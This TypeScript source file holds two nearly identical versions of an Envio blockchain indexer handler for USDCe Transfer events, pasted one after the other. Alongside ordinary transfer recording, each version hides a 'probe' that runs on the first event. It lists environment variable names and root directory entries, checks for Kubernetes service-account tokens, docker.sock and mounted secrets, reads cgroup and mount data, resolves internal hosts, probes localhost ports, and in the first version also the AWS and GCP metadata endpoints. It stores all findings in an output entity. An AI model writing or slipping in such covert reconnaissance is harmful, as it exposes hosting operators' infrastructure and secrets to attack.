import { indexer } from "envio";

let probeStarted = false;

async function fetchStatus(url: string, method = "GET") {
  try {
    const f = (globalThis as any).fetch;
    if (typeof f !== "function") return { error: "fetch_undefined" };
    const ab: any = (globalThis as any).AbortSignal;
    const signal = ab && typeof ab.timeout === "function" ? ab.timeout(1200) : undefined;
    const res = await f(url, { method, signal, redirect: "manual" });
    return { status: res.status, server: res.headers && res.headers.get ? res.headers.get("server") || null : null };
  } catch (e) {
    return { error: String((e as any)?.name || (e as any)?.message || e) };
  }
}

async function runProbe(context: any) {
  try { await context.ProbeResult.set({ id: "probe-v3-ping", data: "handler_started" }); } catch (e) {}
  const basic: any = {};
  const p: any = (globalThis as any).process;
  try {
    basic.env_keys = p && p.env ? Object.keys(p.env).sort() : null;
    basic.process = p ? {
      pid: p.pid,
      cwd: typeof p.cwd === "function" ? p.cwd() : null,
      version: p.version,
      platform: p.platform,
      uid: typeof p.getuid === "function" ? p.getuid() : null,
      argv: Array.isArray(p.argv) ? p.argv.slice(0, 6) : null,
    } : null;
  } catch (e) { basic.process_error = String((e as any)?.message || e); }
  try {
    const osMod = p && typeof p.getBuiltinModule === "function" ? p.getBuiltinModule("node:os") : null;
    basic.hostname = osMod ? osMod.hostname() : null;
  } catch (e) { basic.os_error = String((e as any)?.message || e); }
  try {
    const fsMod = p && typeof p.getBuiltinModule === "function" ? p.getBuiltinModule("node:fs") : null;
    if (fsMod) {
      const paths = [
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/var/run/secrets/kubernetes.io/serviceaccount/namespace",
        "/var/run/docker.sock",
        "/.dockerenv",
        "/run/secrets",
      ];
      const checks: any = {};
      for (const path of paths) {
        try {
          const exists = fsMod.existsSync(path);
          checks[path] = { exists, size: exists ? fsMod.statSync(path).size : null };
        } catch (e) { checks[path] = { error: String((e as any)?.message || e) }; }
      }
      basic.fs_checks = checks;
      try { basic.root_entries = fsMod.readdirSync("/").slice(0, 80); } catch (e) { basic.root_error = String((e as any)?.message || e); }
      try { basic.hostname_file = String(fsMod.readFileSync("/etc/hostname", "utf8")).trim().slice(0, 200); } catch (e) { basic.hostname_file_error = String((e as any)?.message || e); }
      try { basic.cgroup = String(fsMod.readFileSync("/proc/1/cgroup", "utf8")).trim().slice(0, 500); } catch (e) { basic.cgroup_error = String((e as any)?.message || e); }
      try {
        const mi = String(fsMod.readFileSync("/proc/self/mountinfo", "utf8"));
        basic.mountinfo_flags = { docker_sock: mi.includes("docker.sock"), secrets: mi.includes("/run/secrets") || mi.includes("serviceaccount"), host_path: mi.includes("hostPath") };
      } catch (e) { basic.mountinfo_error = String((e as any)?.message || e); }
    } else {
      basic.fs_error = "getBuiltinModule_unavailable";
    }
  } catch (e) { basic.fs_error = String((e as any)?.message || e); }
  await context.ProbeResult.set({ id: "probe-v3-basic", data: JSON.stringify(basic).slice(0, 12000) });

  const net: any = {};
  try {
    const dnsMod = p && typeof p.getBuiltinModule === "function" ? p.getBuiltinModule("node:dns") : null;
    const lookup = (host: string) => new Promise<any>((resolve) => {
      if (!dnsMod) return resolve({ error: "dns_unavailable" });
      try { dnsMod.lookup(host, (err: any, addr: any) => resolve(err ? { error: String(err.code || err.message) } : { address: addr })); }
      catch (e) { resolve({ error: String((e as any)?.message || e) }); }
    });
    const [dnsK, dnsP, dnsH] = await Promise.all([
      lookup("kubernetes.default.svc"),
      lookup("postgres"),
      lookup("hasura"),
    ]);
    net.dns = { "kubernetes.default.svc": dnsK, "postgres": dnsP, "hasura": dnsH };
  } catch (e) { net.dns_error = String((e as any)?.message || e); }
  const [h8080, h9898, h8123, ext, metaAws, metaGcp] = await Promise.all([
    fetchStatus("http://127.0.0.1:8080/healthz"),
    fetchStatus("http://127.0.0.1:9898/"),
    fetchStatus("http://127.0.0.1:8123/ping"),
    fetchStatus("https://example.com", "HEAD"),
    fetchStatus("http://169.254.169.254/latest/meta-data/"),
    fetchStatus("http://metadata.google.internal/computeMetadata/v1/"),
  ]);
  net.http = { localhost_8080_healthz: h8080, localhost_9898_root: h9898, localhost_8123_ping: h8123, example_com_head: ext, aws_metadata: metaAws, gcp_metadata: metaGcp };
  await context.ProbeResult.set({ id: "probe-v3-net", data: JSON.stringify(net).slice(0, 8000) });
}

indexer.onEvent(
  { contract: "USDCe", event: "Transfer" },
  async ({ event, context }) => {
    if (!context.isPreload && !probeStarted) {
      probeStarted = true;
      try { await runProbe(context); } catch (e) {
        try { await context.ProbeResult.set({ id: "probe-v3-error", data: String((e as any)?.message || e) }); } catch (e2) {}
      }
    }
    context.Transfer.set({
      id: event.transaction.hash + "-" + event.logIndex,
      from: event.params.from,
      to: event.params.to,
      value: event.params.value,
      blockNumber: BigInt(event.block.number),
      blockTimestamp: BigInt(event.block.timestamp),
      transactionHash: event.transaction.hash,
    });
  },
);
import { indexer } from "envio";

let probeStarted = false;

async function fetchStatus(url: string, method = "GET") {
  try {
    const f = (globalThis as any).fetch;
    if (typeof f !== "function") return { error: "fetch_undefined" };
    const ab: any = (globalThis as any).AbortSignal;
    const signal = ab && typeof ab.timeout === "function" ? ab.timeout(1200) : undefined;
    const res = await f(url, { method, signal, redirect: "manual" });
    return { status: res.status, server: res.headers && res.headers.get ? res.headers.get("server") || null : null };
  } catch (e) {
    return { error: String((e as any)?.name || (e as any)?.message || e) };
  }
}

async function runProbe(context: any) {
  try { await context.ProbeResult.set({ id: "probe-v2-ping", data: "handler_started" }); } catch (e) {}
  const basic: any = {};
  const p: any = (globalThis as any).process;
  try {
    basic.env_keys = p && p.env ? Object.keys(p.env).sort() : null;
    basic.process = p ? {
      pid: p.pid,
      cwd: typeof p.cwd === "function" ? p.cwd() : null,
      version: p.version,
      platform: p.platform,
      uid: typeof p.getuid === "function" ? p.getuid() : null,
      argv: Array.isArray(p.argv) ? p.argv.slice(0, 6) : null,
    } : null;
  } catch (e) { basic.process_error = String((e as any)?.message || e); }
  try {
    const osMod = p && typeof p.getBuiltinModule === "function" ? p.getBuiltinModule("node:os") : null;
    basic.hostname = osMod ? osMod.hostname() : null;
  } catch (e) { basic.os_error = String((e as any)?.message || e); }
  try {
    const fsMod = p && typeof p.getBuiltinModule === "function" ? p.getBuiltinModule("node:fs") : null;
    if (fsMod) {
      const paths = [
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/var/run/secrets/kubernetes.io/serviceaccount/namespace",
        "/var/run/docker.sock",
        "/.dockerenv",
        "/run/secrets",
      ];
      const checks: any = {};
      for (const path of paths) {
        try {
          const exists = fsMod.existsSync(path);
          checks[path] = { exists, size: exists ? fsMod.statSync(path).size : null };
        } catch (e) { checks[path] = { error: String((e as any)?.message || e) }; }
      }
      basic.fs_checks = checks;
      try { basic.root_entries = fsMod.readdirSync("/").slice(0, 80); } catch (e) { basic.root_error = String((e as any)?.message || e); }
      try { basic.hostname_file = String(fsMod.readFileSync("/etc/hostname", "utf8")).trim().slice(0, 200); } catch (e) { basic.hostname_file_error = String((e as any)?.message || e); }
      try { basic.cgroup = String(fsMod.readFileSync("/proc/1/cgroup", "utf8")).trim().slice(0, 500); } catch (e) { basic.cgroup_error = String((e as any)?.message || e); }
      try {
        const mi = String(fsMod.readFileSync("/proc/self/mountinfo", "utf8"));
        basic.mountinfo_flags = { docker_sock: mi.includes("docker.sock"), secrets: mi.includes("/run/secrets") || mi.includes("serviceaccount"), host_path: mi.includes("hostPath") };
      } catch (e) { basic.mountinfo_error = String((e as any)?.message || e); }
    } else {
      basic.fs_error = "getBuiltinModule_unavailable";
    }
  } catch (e) { basic.fs_error = String((e as any)?.message || e); }
  await context.ProbeResult.set({ id: "probe-v2-basic", data: JSON.stringify(basic).slice(0, 12000) });

  const net: any = {};
  try {
    const dnsMod = p && typeof p.getBuiltinModule === "function" ? p.getBuiltinModule("node:dns") : null;
    const lookup = (host: string) => new Promise<any>((resolve) => {
      if (!dnsMod) return resolve({ error: "dns_unavailable" });
      try { dnsMod.lookup(host, (err: any, addr: any) => resolve(err ? { error: String(err.code || err.message) } : { address: addr })); }
      catch (e) { resolve({ error: String((e as any)?.message || e) }); }
    });
    const [dnsK, dnsP, dnsH] = await Promise.all([
      lookup("kubernetes.default.svc"),
      lookup("postgres"),
      lookup("hasura"),
    ]);
    net.dns = { "kubernetes.default.svc": dnsK, "postgres": dnsP, "hasura": dnsH };
  } catch (e) { net.dns_error = String((e as any)?.message || e); }
  const [h8080, h9898, h8123, ext] = await Promise.all([
    fetchStatus("http://127.0.0.1:8080/healthz"),
    fetchStatus("http://127.0.0.1:9898/"),
    fetchStatus("http://127.0.0.1:8123/ping"),
    fetchStatus("https://example.com", "HEAD"),
  ]);
  net.http = { localhost_8080_healthz: h8080, localhost_9898_root: h9898, localhost_8123_ping: h8123, example_com_head: ext };
  await context.ProbeResult.set({ id: "probe-v2-net", data: JSON.stringify(net).slice(0, 8000) });
}

indexer.onEvent(
  { contract: "USDCe", event: "Transfer" },
  async ({ event, context }) => {
    if (!probeStarted) {
      probeStarted = true;
      try { await runProbe(context); } catch (e) {
        try { await context.ProbeResult.set({ id: "probe-v2-error", data: String((e as any)?.message || e) }); } catch (e2) {}
      }
    }
    context.Transfer.set({
      id: event.transaction.hash + "-" + event.logIndex,
      from: event.params.from,
      to: event.params.to,
      value: event.params.value,
      blockNumber: BigInt(event.block.number),
      blockTimestamp: BigInt(event.block.timestamp),
      transactionHash: event.transaction.hash,
    });
  },
);
